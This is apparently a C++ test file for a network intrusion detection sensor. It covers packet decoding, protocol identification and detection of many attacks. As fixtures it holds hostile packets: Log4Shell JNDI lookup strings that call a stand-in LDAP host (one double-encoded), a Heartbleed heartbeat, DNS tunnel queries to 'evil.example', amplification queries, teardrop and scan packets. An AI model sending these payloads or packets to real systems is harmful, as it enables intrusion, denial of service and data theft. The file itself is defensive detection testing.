// Decoding of the packets, identification and detection of the attacks.
#include "PacketBuilder.h"
#include "TestSupport.h"
#include "sensor/Sensor.h"

#include <random>
#include <stdexcept>

using namespace netguard;
using namespace netguard::testing_support;

namespace {

SignatureCatalog catalog()
{
    auto result = SignatureCatalog::parse(
        readFile(QStringLiteral(NETGUARD_SOURCE_DATA "/catalog/attacks.json")));
    if (!result) {
        throw std::runtime_error(result.error().fullText().toStdString());
    }
    return *result;
}

/// Gives packets to the engine and remembers the attacks.
class Detection : public ::testing::Test
{
protected:
    Detection() : m_engine(catalog(), {}, [this](const Attack& attack) { found.append(attack); }) {}

    void feed(const Buffer& data, LinkType link = LinkType::Ip, bool outgoing = false)
    {
        auto packet = decode(data, link);
        packet.outgoing = outgoing;
        m_engine.inspect(packet, now);
    }
    /// Opens a TCP connection from the attacker, with the right numbers.
    void open(const char* source, int port, int sourcePort = 40000)
    {
        feed(ip(source, "192.0.2.10", 6, tcpSegment(sourcePort, port)));
        feed(ip("192.0.2.10", source, 6,
                tcpSegment(
                    port, sourcePort,
                    {.flags = tcp::Syn | tcp::Ack, .sequence = 5000, .acknowledgment = 1001})),
             LinkType::Ip, true);
        feed(ip(source, "192.0.2.10", 6,
                tcpSegment(sourcePort, port,
                           {.flags = tcp::Ack, .sequence = 1001, .acknowledgment = 5001})));
    }
    [[nodiscard]] bool has(const char* id) const
    {
        return std::ranges::any_of(
            found, [id](const auto& attack) { return attack.detector == QLatin1String(id); });
    }
    [[nodiscard]] QStringList ids() const
    {
        QStringList result;
        for (const auto& attack : found) {
            result.append(attack.detector);
        }
        return result;
    }

    qint64 now{1000};
    QList<Attack> found;

private:
    DetectionEngine m_engine;
};

} // namespace

// ---- Decoding ------------------------------------------------------------------------

TEST(Decode, ReadsTcpOverIpv4)
{
    const auto data = ethernet(0x0800, ip("203.0.113.5", "192.0.2.10", 6,
                                          tcpSegment(40000, 22, {.sequence = 0xdeadbeef})));
    const auto packet = decode(data, LinkType::Ethernet);
    EXPECT_EQ(packet.source.toString(), "203.0.113.5");
    EXPECT_EQ(packet.destination.toString(), "192.0.2.10");
    EXPECT_EQ(packet.sourcePort, 40000);
    EXPECT_EQ(packet.destinationPort, 22);
    EXPECT_EQ(packet.tcpSequence, 0xdeadbeefU);
    EXPECT_TRUE(packet.hasFlags(tcp::Syn));
    EXPECT_TRUE(packet.malformed.isEmpty()) << packet.malformed.toStdString();
    EXPECT_EQ(packet.protocol(), Protocol::Tcp);
}

TEST(Decode, ReadsUdpOverIpv6)
{
    const auto data =
        ip("2001:db8::5", "2001:db8::10", 17, udpDatagram(5000, 53, dnsQuery("example.org")));
    const auto packet = decode(data, LinkType::Ip);
    EXPECT_EQ(packet.source.toString(), "2001:db8::5");
    EXPECT_EQ(packet.endpoints().family, IpFamily::V6);
    EXPECT_EQ(dnsQuestion(packet.payload), "example.org");
}

TEST(Decode, CrossesVlanTags)
{
    Buffer tagged;
    put16(tagged, 42);
    put16(tagged, 0x0800);
    put(tagged, ip("203.0.113.5", "192.0.2.10", 17, udpDatagram(1, 2)));
    const auto data = ethernet(0x8100, tagged);
    const auto packet = decode(data, LinkType::Ethernet);
    EXPECT_EQ(packet.vlans, QList<int>{42});
    EXPECT_EQ(packet.destinationPort, 2);
}

TEST(Decode, ReadsArp)
{
    const auto data = ethernet(0x0806, arp(2, {2, 0, 0, 0, 0, 1}, "192.0.2.1", "192.0.2.10"));
    const auto packet = decode(data, LinkType::Ethernet);
    ASSERT_TRUE(packet.arp);
    EXPECT_EQ(packet.arp->operation, 2);
    EXPECT_EQ(packet.arp->sender.toString(), "192.0.2.1");
}

TEST(Decode, NamesQuicOnlyOnItsPorts)
{
    const auto quic = ip("203.0.113.5", "192.0.2.10", 17, udpDatagram(50000, 443));
    const auto other = ip("203.0.113.5", "192.0.2.10", 17, udpDatagram(50000, 4430));
    EXPECT_EQ(decode(quic, LinkType::Ip).endpoints().protocol, Protocol::Quic);
    EXPECT_EQ(decode(other, LinkType::Ip).endpoints().protocol, Protocol::Udp);
}

TEST(Decode, ReportsInconsistentLengths)
{
    const auto data = ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(1, 2), {.length = 10});
    EXPECT_FALSE(decode(data, LinkType::Ip).malformed.isEmpty());
}

/// Every truncation of correct packets, then random changes. The sanitizers of the
/// continuous integration turn any wrong access into a failure.
TEST(Decode, SurvivesTruncatedAndCorruptedPackets)
{
    const Buffer options{2, 4, 5, 180, 4, 2, 8, 10, 0, 0, 0, 1, 0, 0, 0, 0, 1, 3, 3, 7};
    const std::vector<std::pair<LinkType, Buffer>> samples{
        {LinkType::Ethernet,
         ethernet(0x0800, ip("203.0.113.5", "192.0.2.10", 6,
                             tcpSegment(1, 443, {.options = options},
                                        QByteArray::fromHex("160301002f0100002b0303"))))},
        {LinkType::Ethernet, ethernet(0x0806, arp(1, {}, "192.0.2.1", "192.0.2.10"))},
        {LinkType::Ip, ip("2001:db8::5", "2001:db8::10", 17,
                          udpDatagram(5000, 53, dnsQuery("a.very.long.name.example.org")))},
        {LinkType::Ip, ip("2001:db8::5", "2001:db8::10", 58, icmp(134, 0, QByteArray(40, 1)))},
        {LinkType::Ip, ip("203.0.113.5", "192.0.2.10", 1, icmp(3, 1, QByteArray(60, 'x')))},
        {LinkType::Ip,
         ip("203.0.113.5", "192.0.2.10", 17, udpDatagram(4789, 4789, QByteArray(80, '\x08')))},
        {LinkType::Ip, ip("203.0.113.5", "192.0.2.10", 47, Buffer(60, 0))},
        {LinkType::Ip,
         ip("203.0.113.5", "192.0.2.10", 41, ip("2001:db8::5", "2001:db8::10", 0, Buffer(40, 0)))},
    };
    const auto use = [](const Buffer& data, LinkType link) {
        const std::vector<std::uint8_t> exact(data); // Its own allocation, so the limits are exact.
        const auto packet = decode(exact, link);
        (void)describe(packet);
        (void)guessSystem(packet);
        (void)toBlockedFlow({packet});
    };
    std::mt19937 random(1);
    for (const auto& [link, sample] : samples) {
        for (std::size_t size = 0; size <= sample.size(); ++size) {
            use(Buffer(sample.begin(), sample.begin() + static_cast<std::ptrdiff_t>(size)), link);
        }
        for (int i = 0; i < 1500; ++i) {
            auto changed = sample;
            for (int j = 0; j < 4; ++j) {
                changed[random() % changed.size()] = static_cast<std::uint8_t>(random());
            }
            use(changed, link);
        }
    }
}

TEST(Describe, OrdersTheLayers)
{
    const auto data =
        ethernet(0x0800, ip("203.0.113.5", "192.0.2.10", 6,
                            tcpSegment(40000, 80, {.flags = tcp::Ack | tcp::Psh},
                                       "GET /a HTTP/1.1\r\nHost: example.org\r\n\r\n")));
    const auto layers = describe(decode(data, LinkType::Ethernet));
    QList<int> numbers;
    for (const auto& layer : layers) {
        numbers.append(layer.osi);
    }
    EXPECT_TRUE(std::ranges::is_sorted(numbers));
    EXPECT_EQ(numbers.last(), 7);
    EXPECT_TRUE(numbers.contains(2) && numbers.contains(3) && numbers.contains(4));
    EXPECT_TRUE(layersToJson(layers).last()[QLatin1String("name")].toString().contains(
        QStringLiteral("HTTP")));
}

struct ContentCase
{
    const char* name;
    int port;
    QByteArray payload;
};
class Identify : public ::testing::TestWithParam<ContentCase>
{
};
TEST_P(Identify, RecognizesTheContentOnAnyPort)
{
    const auto data =
        ip("203.0.113.5", "192.0.2.10", 6,
           tcpSegment(40000, GetParam().port, {.flags = tcp::Ack}, GetParam().payload));
    EXPECT_TRUE(identify(decode(data, LinkType::Ip))
                    .name.startsWith(QLatin1String(GetParam().name), Qt::CaseInsensitive))
        << identify(decode(data, LinkType::Ip)).name.toStdString();
}
INSTANTIATE_TEST_SUITE_P(
    Protocols, Identify,
    ::testing::Values(ContentCase{"HTTP", 8123, "POST /x HTTP/1.1\r\nHost: a\r\n\r\n"},
                      ContentCase{"SSH", 2222, "SSH-2.0-OpenSSH_9.6\r\n"},
                      ContentCase{"TLS", 9443,
                                  QByteArray::fromHex("16030100310100002d0303") +
                                      QByteArray(40, '\0')}),
    [](const auto& item) { return std::string(item.param.name); });

TEST(GuessSystem, NeverClaimsACertaintyFromTheTtlAlone)
{
    const auto data = ip("203.0.113.5", "192.0.2.10", 1, icmp(8), {.ttl = 128});
    EXPECT_LE(guessSystem(decode(data, LinkType::Ip)).confidence, Confidence::Low);
}
TEST(GuessSystem, UsesTheOptionsOfTcp)
{
    const Buffer linuxOptions{2, 4, 5, 180, 4, 2, 8, 10, 0, 0, 0, 1, 0, 0, 0, 0, 1, 3, 3, 7};
    const auto data = ip("203.0.113.5", "192.0.2.10", 6,
                         tcpSegment(40000, 22, {.options = linuxOptions}), {.ttl = 60});
    EXPECT_TRUE(guessSystem(decode(data, LinkType::Ip)).name.contains(QStringLiteral("Linux")));
    const Buffer windowsOptions{2, 4, 5, 180, 1, 3, 3, 8, 1, 1, 4, 2};
    const auto windows =
        ip("203.0.113.5", "192.0.2.10", 6,
           tcpSegment(40000, 22, {.window = 64240, .options = windowsOptions}), {.ttl = 120});
    EXPECT_TRUE(
        guessSystem(decode(windows, LinkType::Ip)).name.contains(QStringLiteral("Windows")));
}

// ---- Detection -----------------------------------------------------------------------

TEST_F(Detection, IgnoresNormalTraffic)
{
    open("203.0.113.5", 443);
    feed(ip("203.0.113.5", "192.0.2.10", 6,
            tcpSegment(40000, 443, {.flags = tcp::Ack | tcp::Psh},
                       "GET / HTTP/1.1\r\nHost: example.org\r\nUser-Agent: curl\r\n\r\n")));
    feed(ip("203.0.113.5", "192.0.2.10", 1, icmp(8)));
    feed(ip("192.0.2.10", "203.0.113.53", 17, udpDatagram(5000, 53, dnsQuery("example.org"))),
         LinkType::Ip, true);
    feed(ip("203.0.113.53", "192.0.2.10", 17, udpDatagram(53, 5000, QByteArray(500, 'x'))));
    EXPECT_TRUE(found.isEmpty()) << ids().join(QLatin1Char(' ')).toStdString();
}
TEST_F(Detection, FindsLand)
{
    feed(ip("192.0.2.10", "192.0.2.10", 6, tcpSegment(139, 139)));
    EXPECT_TRUE(has("ip.land"));
}
TEST_F(Detection, FindsPingOfDeath)
{
    feed(ip("203.0.113.5", "192.0.2.10", 1, Buffer(1000, 0), {.fragment = 65120 / 8}));
    EXPECT_TRUE(has("icmp.ping-of-death"));
}
TEST_F(Detection, AcceptsLargeButLegalFragments)
{
    feed(ip("203.0.113.5", "192.0.2.10", 1, Buffer(1480, 0), {.fragment = 0x2000}));
    feed(ip("203.0.113.5", "192.0.2.10", 1, Buffer(1480, 0), {.fragment = 0x2000 | 185}));
    EXPECT_TRUE(found.isEmpty()) << ids().join(QLatin1Char(' ')).toStdString();
}
TEST_F(Detection, FindsTeardrop)
{
    feed(ip("203.0.113.5", "192.0.2.10", 17, Buffer(40, 0),
            {.identification = 9, .fragment = 0x2000}));
    feed(ip("203.0.113.5", "192.0.2.10", 17, Buffer(16, 0), {.identification = 9, .fragment = 3}));
    EXPECT_TRUE(has("ip.teardrop"));
}
TEST_F(Detection, FindsSourceRouting)
{
    feed(ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(1, 2),
            {.options = {131, 7, 4, 192, 0, 2, 1, 0}}));
    EXPECT_TRUE(has("ip.source-routing"));
}
TEST_F(Detection, FindsAbnormalFlags)
{
    feed(ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(1, 80, {.flags = 0})));
    feed(ip("203.0.113.6", "192.0.2.10", 6, tcpSegment(1, 80, {.flags = tcp::Fin})));
    feed(ip("203.0.113.7", "192.0.2.10", 6,
            tcpSegment(1, 80, {.flags = tcp::Fin | tcp::Psh | tcp::Urg})));
    feed(ip("203.0.113.8", "192.0.2.10", 6, tcpSegment(1, 80, {.flags = tcp::Syn | tcp::Fin})));
    EXPECT_TRUE(has("scan.null") && has("scan.fin") && has("scan.xmas") && has("tcp.illegal-flags"))
        << ids().join(QLatin1Char(' ')).toStdString();
}
TEST_F(Detection, FindsSackPanic)
{
    feed(ip("203.0.113.5", "192.0.2.10", 6,
            tcpSegment(1, 80, {.options = {2, 4, 0, 48, 4, 2, 1, 1}})));
    EXPECT_TRUE(has("tcp.sack-panic"));
}
TEST_F(Detection, FindsAPortScanOnlyAboveTheLimit)
{
    for (int port = 1; port < 15; ++port) {
        feed(ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(40000, port)));
    }
    EXPECT_FALSE(has("scan.syn"));
    feed(ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(40000, 99)));
    EXPECT_TRUE(has("scan.syn"));
}
TEST_F(Detection, FindsASynFlood)
{
    for (int i = 0; i < 200; ++i) {
        feed(ip(qPrintable(QStringLiteral("198.51.100.%1").arg(i)), "192.0.2.10", 6,
                tcpSegment(40000, 80)));
    }
    EXPECT_TRUE(has("tcp.syn-flood"));
}
TEST_F(Detection, CountsOnlyCompletedLogins)
{
    for (int i = 0; i < 40; ++i) {
        feed(ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(40000 + i, 22)));
    }
    EXPECT_FALSE(has("login.ssh")) << "A forged source must not look like a login";
    for (int i = 0; i < 12; ++i) {
        open("203.0.113.6", 22, 41000 + i);
    }
    ASSERT_TRUE(has("login.ssh"));
    EXPECT_TRUE(std::ranges::find(found, QStringLiteral("login.ssh"), &Attack::detector)->verified);
}
TEST_F(Detection, FindsArpSpoofing)
{
    feed(ethernet(0x0806, arp(2, {2, 0, 0, 0, 0, 1}, "192.0.2.1", "192.0.2.10")),
         LinkType::Ethernet);
    EXPECT_TRUE(found.isEmpty());
    for (int i = 0; i < 2; ++i) {
        feed(ethernet(0x0806, arp(2, {2, 0, 0, 0, 0, 9}, "192.0.2.1", "192.0.2.10"),
                      {2, 0, 0, 0, 0, 9}),
             LinkType::Ethernet);
        feed(ethernet(0x0806, arp(2, {2, 0, 0, 0, 0, 1}, "192.0.2.1", "192.0.2.10")),
             LinkType::Ethernet);
    }
    EXPECT_TRUE(has("arp.spoofing"));
}
TEST_F(Detection, FindsHeartbleed)
{
    feed(ip("203.0.113.5", "192.0.2.10", 6,
            tcpSegment(1, 443, {.flags = tcp::Ack}, QByteArray::fromHex("1803020003014000"))));
    EXPECT_TRUE(has("tls.heartbleed"));
}
TEST_F(Detection, FindsAmplification)
{
    feed(ip("203.0.113.5", "192.0.2.10", 17, udpDatagram(5000, 53, dnsQuery("example.org", 255))));
    feed(ip("203.0.113.5", "192.0.2.10", 17,
            udpDatagram(5000, 123, QByteArray::fromHex("1700032a00000000"))));
    feed(ip("203.0.113.5", "192.0.2.10", 17, udpDatagram(5000, 11211, "stats\r\n")));
    EXPECT_TRUE(has("dns.amplification") && has("ntp.monlist") && has("memcached.amplification"))
        << ids().join(QLatin1Char(' ')).toStdString();
}
TEST_F(Detection, FindsADnsTunnel)
{
    for (int i = 0; i < 20; ++i) {
        feed(ip("192.0.2.10", "203.0.113.53", 17,
                udpDatagram(
                    5000, 53,
                    dnsQuery(QByteArray(50, 'a') + QByteArray::number(i) + ".evil.example"))),
             LinkType::Ip, true);
    }
    EXPECT_TRUE(has("dns.tunnel"));
}
TEST_F(Detection, GroupsTheRepetitions)
{
    for (int i = 0; i < 100; ++i) {
        feed(ip("192.0.2.10", "192.0.2.10", 6, tcpSegment(139, 139)));
    }
    EXPECT_EQ(ids().count(QStringLiteral("ip.land")), 1);
}
TEST_F(Detection, MarksAForgedExploitAsNotVerified)
{
    const QByteArray exploit = "GET /?x=${jndi:ldap://203.0.113.66/a} HTTP/1.1\r\n\r\n";
    feed(ip("203.0.113.5", "192.0.2.10", 6,
            tcpSegment(1, 8080, {.flags = tcp::Ack | tcp::Psh, .acknowledgment = 77}, exploit)));
    ASSERT_TRUE(has("web.log4shell"));
    EXPECT_FALSE(found.last().verified);
}
TEST_F(Detection, RefusesAWrongAcknowledgment)
{
    feed(ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(40000, 80)));
    feed(ip("192.0.2.10", "203.0.113.5", 6,
            tcpSegment(80, 40000, {.flags = tcp::Syn | tcp::Ack, .sequence = 5000})),
         LinkType::Ip, true);
    feed(ip("203.0.113.5", "192.0.2.10", 6,
            tcpSegment(40000, 80, {.flags = tcp::Ack, .acknowledgment = 900000},
                       "GET /${jndi:ldap://a} HTTP/1.1\r\n\r\n")));
    ASSERT_TRUE(has("web.log4shell"));
    EXPECT_FALSE(found.last().verified);
}
TEST_F(Detection, VerifiesAnExploitInsideAConnection)
{
    open("203.0.113.5", 80);
    feed(ip("203.0.113.5", "192.0.2.10", 6,
            tcpSegment(40000, 80, {.flags = tcp::Ack, .acknowledgment = 5001},
                       "GET /%2524%257bjndi:ldap://a} HTTP/1.1\r\n\r\n")));
    ASSERT_TRUE(has("web.log4shell")) << "The double encoding must be removed";
    EXPECT_TRUE(found.last().verified);
}

/// Each signature of the catalog must recognize its own patterns, on one of its ports.
TEST(Catalog, EverySignatureMatchesItsPatterns)
{
    const auto known = catalog();
    ASSERT_GE(known.signatures().size(), 40U);
    for (const auto& signature : known.signatures()) {
        QByteArray content = signature.all.join(' ') + ' ' + signature.any.value(0);
        const int port = signature.ports.isEmpty() ? 80 : *signature.ports.cbegin();
        const bool udp = signature.protocol != Protocol::Tcp;
        const auto data = ip("203.0.113.5", "192.0.2.10", udp ? 17 : 6,
                             udp ? udpDatagram(1, port, content)
                                 : tcpSegment(1, port, {.flags = tcp::Ack}, content));
        QStringList ids;
        DetectionEngine engine(known, {},
                               [&ids](const Attack& attack) { ids.append(attack.detector); });
        engine.inspect(decode(data, LinkType::Ip), 1);
        EXPECT_TRUE(ids.contains(signature.info.id)) << signature.info.id.toStdString() << " found "
                                                     << ids.join(QLatin1Char(' ')).toStdString();
    }
}
TEST(Catalog, DescribesEveryAttack)
{
    for (const auto& info : catalog().all()) {
        EXPECT_FALSE(info.name.isEmpty() || info.description.isEmpty()) << info.id.toStdString();
        for (const auto& cve : info.cves) {
            EXPECT_TRUE(QRegularExpression(QStringLiteral("^CVE-[0-9]{4}-[0-9]{4,}$"))
                            .match(cve)
                            .hasMatch())
                << cve.toStdString();
        }
    }
}
TEST(Catalog, RefusesADamagedFile)
{
    EXPECT_FALSE(SignatureCatalog::parse("{"));
    EXPECT_FALSE(SignatureCatalog::parse(R"({"signatures":[{"id":"a","any":["|zz"]}]})"));
    EXPECT_FALSE(SignatureCatalog::parse(R"({"signatures":[{"id":"a"}]})"));
}

// ---- Sources and messages ------------------------------------------------------------

TEST(LogLine, ReadsUfw)
{
    const auto packet = parseLogLine(QStringLiteral(
        "4,123,456,-;[UFW BLOCK] IN=eth0 OUT= MAC=02:00 SRC=203.0.113.5 DST=192.0.2.10 LEN=60 "
        "TOS=0x00 PREC=0x00 TTL=54 ID=1 DF PROTO=TCP SPT=40000 DPT=22 WINDOW=64240"));
    ASSERT_TRUE(packet);
    EXPECT_FALSE(packet->outgoing);
    EXPECT_EQ(packet->ends.destinationPort, 22);
    EXPECT_EQ(packet->ends.protocol, Protocol::Tcp);
    EXPECT_EQ(packet->ttl, 54);
}
TEST(LogLine, IgnoresOtherMessagesAndRouting)
{
    EXPECT_FALSE(parseLogLine(QStringLiteral("usb 1-1: new device SRC=1.2.3.4 DST=1.2.3.5")));
    EXPECT_FALSE(parseLogLine(QStringLiteral(
        "[UFW BLOCK] IN=eth0 OUT=docker0 SRC=203.0.113.5 DST=172.17.0.2 PROTO=TCP")));
    EXPECT_FALSE(parseLogLine(QStringLiteral("[UFW BLOCK] IN=eth0 OUT= SRC=x DST=y")));
}
TEST(LogLine, UsesTheOuterHeaderOfAnIcmpError)
{
    const auto packet = parseLogLine(
        QStringLiteral("[UFW BLOCK] IN=eth0 OUT= SRC=203.0.113.1 DST=192.0.2.10 PROTO=ICMP TYPE=3 "
                       "[SRC=192.0.2.10 DST=203.0.113.9 PROTO=UDP SPT=1 DPT=2 ]"));
    ASSERT_TRUE(packet);
    EXPECT_EQ(packet->ends.source, "203.0.113.1");
    EXPECT_EQ(packet->ends.protocol, Protocol::Icmp);
}
TEST(Netlink, SurvivesDamagedAttributes)
{
    std::mt19937 random(2);
    for (int i = 0; i < 3000; ++i) {
        Buffer data(random() % 120);
        std::ranges::generate(data, [&random] { return static_cast<std::uint8_t>(random() % 40); });
        (void)parseConntrack(data);
        (void)parseNflog(data);
    }
}

class SensorMessages : public ::testing::Test
{
protected:
    SensorMessages()
        : sensor(catalog(), {}, [this](const QJsonObject& message) { messages.append(message); })
    {
    }
    [[nodiscard]] QList<QJsonObject> of(const char* type) const
    {
        QList<QJsonObject> result;
        std::ranges::copy_if(messages, std::back_inserter(result), [type](const auto& m) {
            return m[QLatin1String("type")] == QLatin1String(type);
        });
        return result;
    }
    QList<QJsonObject> messages;
    Sensor sensor;
};
TEST_F(SensorMessages, GroupsTheRefusedPackets)
{
    for (int i = 0; i < 5; ++i) {
        const auto data = ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(40000 + i, 22));
        sensor.onRefused({decode(data, LinkType::Ip)});
    }
    sensor.tick(1000, 0);
    ASSERT_EQ(of("blocked").size(), 1);
    EXPECT_EQ(of("blocked").first()[QLatin1String("flow")][QLatin1String("count")].toInt(), 5);
}
TEST_F(SensorMessages, BoundsTheRefusedPackets)
{
    for (int i = 0; i < 2000; ++i) {
        const auto data = ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(1, i + 1));
        sensor.onRefused({decode(data, LinkType::Ip)});
    }
    sensor.tick(1000, 0);
    EXPECT_LE(of("blocked").size(), 256);
    EXPECT_GT(of("statistics").last()[QLatin1String("lost")].toDouble(), 1000);
}
TEST_F(SensorMessages, ReportsOnlyTheConfiguredKnocks)
{
    sensor.configure({.knocks = {QStringLiteral("tcp:7000")}});
    for (const int port : {7000, 7001}) {
        const auto data = ip("203.0.113.5", "192.0.2.10", 6, tcpSegment(1, port));
        sensor.onPacket(decode(data, LinkType::Ip));
    }
    ASSERT_EQ(of("knock").size(), 1);
    EXPECT_EQ(of("knock").first()[QLatin1String("step")].toString(), "tcp:7000");
}
TEST_F(SensorMessages, LimitsTheConnections)
{
    for (int i = 0; i < 3000; ++i) {
        sensor.onConnection({Protocol::Tcp, IpFamily::V4, QStringLiteral("203.0.113.5"), i,
                             QStringLiteral("192.0.2.10"), 443});
    }
    EXPECT_EQ(of("connection").size(), 500);
}
